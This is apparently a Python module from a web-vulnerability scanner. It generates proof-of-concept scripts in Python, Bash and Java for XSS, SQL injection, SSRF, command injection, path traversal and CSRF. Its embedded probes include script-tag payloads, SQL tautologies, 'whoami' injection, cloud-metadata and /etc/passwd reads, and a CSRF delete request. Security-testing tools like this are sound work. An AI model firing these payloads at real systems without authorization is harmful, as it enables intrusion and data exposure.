from typing import Dict, Any, List
from colorama import Fore, Style
import os

class POCGenerator:
    def __init__(self):
        self.poc_scripts = []
    
    def generate_poc(self, vulnerability: Dict[str, Any]) -> Dict[str, str]:
        vuln_type = vulnerability.get('type', '')
        url = vulnerability.get('url', '')
        parameter = vulnerability.get('parameter', '')
        payload = vulnerability.get('payload', '')
        
        pocs = {}
        
        if 'XSS' in vuln_type or 'Cross-Site Scripting' in vuln_type:
            pocs['python'] = self.generate_xss_python(url, parameter, payload)
            pocs['bash'] = self.generate_xss_bash(url, parameter, payload)
            pocs['java'] = self.generate_xss_java(url, parameter, payload)
        
        elif 'SQL' in vuln_type:
            pocs['python'] = self.generate_sqli_python(url, parameter, payload)
            pocs['bash'] = self.generate_sqli_bash(url, parameter, payload)
            pocs['java'] = self.generate_sqli_java(url, parameter, payload)
        
        elif 'SSRF' in vuln_type:
            pocs['python'] = self.generate_ssrf_python(url, parameter)
            pocs['bash'] = self.generate_ssrf_bash(url, parameter)
            pocs['java'] = self.generate_ssrf_java(url, parameter)
        
        elif 'Command Injection' in vuln_type:
            pocs['python'] = self.generate_command_injection_python(url, parameter)
            pocs['bash'] = self.generate_command_injection_bash(url, parameter)
            pocs['java'] = self.generate_command_injection_java(url, parameter)
        
        elif 'Path Traversal' in vuln_type or 'Directory Traversal' in vuln_type:
            pocs['python'] = self.generate_path_traversal_python(url, parameter)
            pocs['bash'] = self.generate_path_traversal_bash(url, parameter)
            pocs['java'] = self.generate_path_traversal_java(url, parameter)
        
        elif 'CSRF' in vuln_type:
            pocs['python'] = self.generate_csrf_python(url)
            pocs['bash'] = self.generate_csrf_bash(url)
            pocs['java'] = self.generate_csrf_java(url)
        
        else:
            pocs['python'] = self.generate_generic_python(url, parameter, payload)
            pocs['bash'] = self.generate_generic_bash(url, parameter, payload)
            pocs['java'] = self.generate_generic_java(url, parameter, payload)
        
        return pocs
    
    def generate_xss_python(self, url: str, parameter: str, payload: str) -> str:
        return f'''#!/usr/bin/env python3
"""
XSS Proof of Concept
Target: {url}
Parameter: {parameter}
Vulnerability: Cross-Site Scripting (XSS)
"""

import requests
from urllib.parse import urlencode

def test_xss():
    target_url = "{url}"
    
    xss_payloads = [
        "<script>alert('XSS')</script>",
        "\\"><script>alert(document.domain)</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
    ]
    
    for payload in xss_payloads:
        params = {{"{parameter}": payload}}
        
        print(f"[*] Testing payload: {{payload}}")
        
        response = requests.get(target_url, params=params)
        
        if payload in response.text:
            print(f"[+] VULNERABLE! Payload reflected in response")
            print(f"[+] URL: {{response.url}}")
            return True
        else:
            print(f"[-] Payload not reflected")
    
    return False

if __name__ == "__main__":
    print("[*] XSS POC - FOR AUTHORIZED TESTING ONLY")
    test_xss()
'''
    
    def generate_xss_bash(self, url: str, parameter: str, payload: str) -> str:
        return f'''#!/bin/bash
# XSS Proof of Concept
# Target: {url}
# Parameter: {parameter}

echo "[*] XSS POC - FOR AUTHORIZED TESTING ONLY"

TARGET="{url}"
PARAM="{parameter}"

PAYLOADS=(
    "<script>alert('XSS')</script>"
    '"><script>alert(1)</script>'
    "<img src=x onerror=alert('XSS')>"
)

for payload in "${{PAYLOADS[@]}}"; do
    echo "[*] Testing: $payload"
    
    encoded_payload=$(echo -n "$payload" | jq -sRr @uri)
    test_url="${{TARGET}}?${{PARAM}}=${{encoded_payload}}"
    
    response=$(curl -s "$test_url")
    
    if echo "$response" | grep -q "$payload"; then
        echo "[+] VULNERABLE! Payload reflected"
        echo "[+] URL: $test_url"
    else
        echo "[-] Payload not reflected"
    fi
done
'''
    
    def generate_xss_java(self, url: str, parameter: str, payload: str) -> str:
        return f'''import java.net.*;
import java.io.*;

/**
 * XSS Proof of Concept
 * Target: {url}
 * Parameter: {parameter}
 * FOR AUTHORIZED TESTING ONLY
 */
public class XSSPoC {{
    
    public static void main(String[] args) {{
        String targetUrl = "{url}";
        String parameter = "{parameter}";
        
        String[] payloads = {{
            "<script>alert('XSS')</script>",
            "\\"><script>alert(1)</script>",
            "<img src=x onerror=alert('XSS')>"
        }};
        
        System.out.println("[*] XSS POC - FOR AUTHORIZED TESTING ONLY");
        
        for (String payload : payloads) {{
            try {{
                String encodedPayload = URLEncoder.encode(payload, "UTF-8");
                String testUrl = targetUrl + "?" + parameter + "=" + encodedPayload;
                
                System.out.println("[*] Testing: " + payload);
                
                URL url = new URL(testUrl);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                
                BufferedReader in = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                String response = "";
                String line;
                
                while ((line = in.readLine()) != null) {{
                    response += line;
                }}
                in.close();
                
                if (response.contains(payload)) {{
                    System.out.println("[+] VULNERABLE! Payload reflected");
                }} else {{
                    System.out.println("[-] Payload not reflected");
                }}
                
            }} catch (Exception e) {{
                System.err.println("[!] Error: " + e.getMessage());
            }}
        }}
    }}
}}
'''
    
    def generate_sqli_python(self, url: str, parameter: str, payload: str) -> str:
        return f'''#!/usr/bin/env python3
"""
SQL Injection Proof of Concept
Target: {url}
Parameter: {parameter}
"""

import requests

def test_sqli():
    target_url = "{url}"
    
    sqli_payloads = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "' UNION SELECT NULL--",
        "1' AND '1'='1",
        "' AND SLEEP(5)--",
    ]
    
    for payload in sqli_payloads:
        params = {{"{parameter}": payload}}
        
        print(f"[*] Testing SQL injection with: {{payload}}")
        
        try:
            response = requests.get(target_url, params=params, timeout=10)
            
            sql_errors = [
                "SQL syntax",
                "mysql_fetch",
                "ORA-",
                "PostgreSQL",
                "SQLite",
                "SQLSTATE",
            ]
            
            for error in sql_errors:
                if error in response.text:
                    print(f"[+] VULNERABLE! SQL error detected: {{error}}")
                    print(f"[+] URL: {{response.url}}")
                    return True
        
        except requests.exceptions.Timeout:
            if "SLEEP" in payload:
                print(f"[+] Possible time-based SQL injection (timeout)")
        
        except Exception as e:
            print(f"[!] Error: {{str(e)}}")
    
    return False

if __name__ == "__main__":
    print("[*] SQL Injection POC - FOR AUTHORIZED TESTING ONLY")
    test_sqli()
'''
    
    def generate_sqli_bash(self, url: str, parameter: str, payload: str) -> str:
        return f'''#!/bin/bash
# SQL Injection Proof of Concept

TARGET="{url}"
PARAM="{parameter}"

echo "[*] SQL Injection POC - FOR AUTHORIZED TESTING ONLY"

PAYLOADS=(
    "' OR '1'='1"
    "' OR '1'='1' --"
    "' UNION SELECT NULL--"
)

for payload in "${{PAYLOADS[@]}}"; do
    echo "[*] Testing: $payload"
    
    response=$(curl -s -G --data-urlencode "${{PARAM}}=${{payload}}" "${{TARGET}}")
    
    if echo "$response" | grep -iE "(SQL syntax|mysql_fetch|PostgreSQL|SQLite)"; then
        echo "[+] VULNERABLE! SQL error detected"
    fi
done
'''
    
    def generate_sqli_java(self, url: str, parameter: str, payload: str) -> str:
        return f'''// SQL Injection POC - Java
import java.net.*;
import java.io.*;

public class SQLiPoC {{
    public static void main(String[] args) {{
        String targetUrl = "{url}";
        // Add SQL injection test logic here
        System.out.println("[*] SQL Injection POC");
    }}
}}
'''
    
    def generate_generic_python(self, url: str, parameter: str, payload: str) -> str:
        return f'''#!/usr/bin/env python3
"""
Generic Vulnerability POC
Target: {url}
"""

import requests

def test_vulnerability():
    url = "{url}"
    param = "{parameter}"
    payload = "{payload}"
    
    print("[*] Testing vulnerability...")
    response = requests.get(url, params={{param: payload}})
    print(f"[*] Response status: {{response.status_code}}")
    print(f"[*] URL: {{response.url}}")

if __name__ == "__main__":
    test_vulnerability()
'''
    
    def generate_generic_bash(self, url: str, parameter: str, payload: str) -> str:
        return f'''#!/bin/bash
# Generic Vulnerability POC
curl -s "{url}?{parameter}={payload}"
'''
    
    def generate_generic_java(self, url: str, parameter: str, payload: str) -> str:
        return f'''// Generic Vulnerability POC
public class GenericPoC {{
    public static void main(String[] args) {{
        // Target: {url}
        System.out.println("Generic POC");
    }}
}}
'''
    
    def generate_ssrf_python(self, url: str, parameter: str) -> str:
        return f'''#!/usr/bin/env python3
"""
SSRF Proof of Concept
Target: {url}
Parameter: {parameter}
"""

import requests

def test_ssrf():
    target_url = "{url}"
    
    ssrf_payloads = [
        "http://127.0.0.1",
        "http://localhost",
        "http://169.254.169.254/latest/meta-data/",
        "file:///etc/passwd",
    ]
    
    for payload in ssrf_payloads:
        params = {{"{parameter}": payload}}
        print(f"[*] Testing SSRF with: {{payload}}")
        
        try:
            response = requests.get(target_url, params=params, timeout=10)
            print(f"[*] Response length: {{len(response.text)}}")
        except Exception as e:
            print(f"[!] Error: {{str(e)}}")

if __name__ == "__main__":
    print("[*] SSRF POC - FOR AUTHORIZED TESTING ONLY")
    test_ssrf()
'''
    
    def generate_ssrf_bash(self, url: str, parameter: str) -> str:
        return f'''#!/bin/bash
# SSRF POC
TARGET="{url}"
PARAM="{parameter}"

curl -s "${{TARGET}}?${{PARAM}}=http://127.0.0.1"
'''
    
    def generate_ssrf_java(self, url: str, parameter: str) -> str:
        return f'''// SSRF POC
public class SSRFPoC {{
    public static void main(String[] args) {{
        // Target: {url}
        System.out.println("SSRF POC");
    }}
}}
'''
    
    def generate_command_injection_python(self, url: str, parameter: str) -> str:
        return f'''#!/usr/bin/env python3
# Command Injection POC
import requests

url = "{url}"
payloads = ["; whoami", "| whoami", "` whoami`"]

for payload in payloads:
    print(f"[*] Testing: {{payload}}")
    response = requests.get(url, params={{"{parameter}": payload}})
'''
    
    def generate_command_injection_bash(self, url: str, parameter: str) -> str:
        return f'''#!/bin/bash
# Command Injection POC
curl -s "{url}?{parameter}=; whoami"
'''
    
    def generate_command_injection_java(self, url: str, parameter: str) -> str:
        return f'''// Command Injection POC
public class CmdInjPoC {{
    // Target: {url}
}}
'''
    
    def generate_path_traversal_python(self, url: str, parameter: str) -> str:
        return f'''#!/usr/bin/env python3
# Path Traversal POC
import requests

url = "{url}"
payloads = ["../../../etc/passwd", "..\\..\\..\\windows\\win.ini"]

for payload in payloads:
    response = requests.get(url, params={{"{parameter}": payload}})
    if "root:" in response.text or "[extensions]" in response.text:
        print("[+] VULNERABLE!")
'''
    
    def generate_path_traversal_bash(self, url: str, parameter: str) -> str:
        return f'''#!/bin/bash
# Path Traversal POC
curl -s "{url}?{parameter}=../../../etc/passwd"
'''
    
    def generate_path_traversal_java(self, url: str, parameter: str) -> str:
        return f'''// Path Traversal POC
public class PathTraversalPoC {{
    // Target: {url}
}}
'''
    
    def generate_csrf_python(self, url: str) -> str:
        return f'''#!/usr/bin/env python3
# CSRF POC
import requests

url = "{url}"
# Test CSRF vulnerability
response = requests.post(url, data={{"action": "delete"}})
print(f"Status: {{response.status_code}}")
'''
    
    def generate_csrf_bash(self, url: str) -> str:
        return f'''#!/bin/bash
# CSRF POC
curl -X POST "{url}" -d "action=delete"
'''
    
    def generate_csrf_java(self, url: str) -> str:
        return f'''// CSRF POC
public class CSRFPoC {{
    // Target: {url}
}}
'''
    
    def save_pocs(self, vulnerability: Dict[str, Any], output_dir: str = "pocs") -> List[str]:
        os.makedirs(output_dir, exist_ok=True)
        
        pocs = self.generate_poc(vulnerability)
        saved_files = []
        
        vuln_name = vulnerability.get('type', 'vulnerability').replace(' ', '_').replace('/', '_')
        
        for lang, code in pocs.items():
            ext = {"python": "py", "bash": "sh", "java": "java"}[lang]
            filename = f"{output_dir}/{vuln_name}_poc.{ext}"
            
            with open(filename, 'w') as f:
                f.write(code)
            
            if ext == "sh" or ext == "py":
                os.chmod(filename, 0o755)
            
            saved_files.append(filename)
            print(f"{Fore.GREEN}[+] Saved {lang} POC: {filename}{Style.RESET_ALL}")
        
        return saved_files
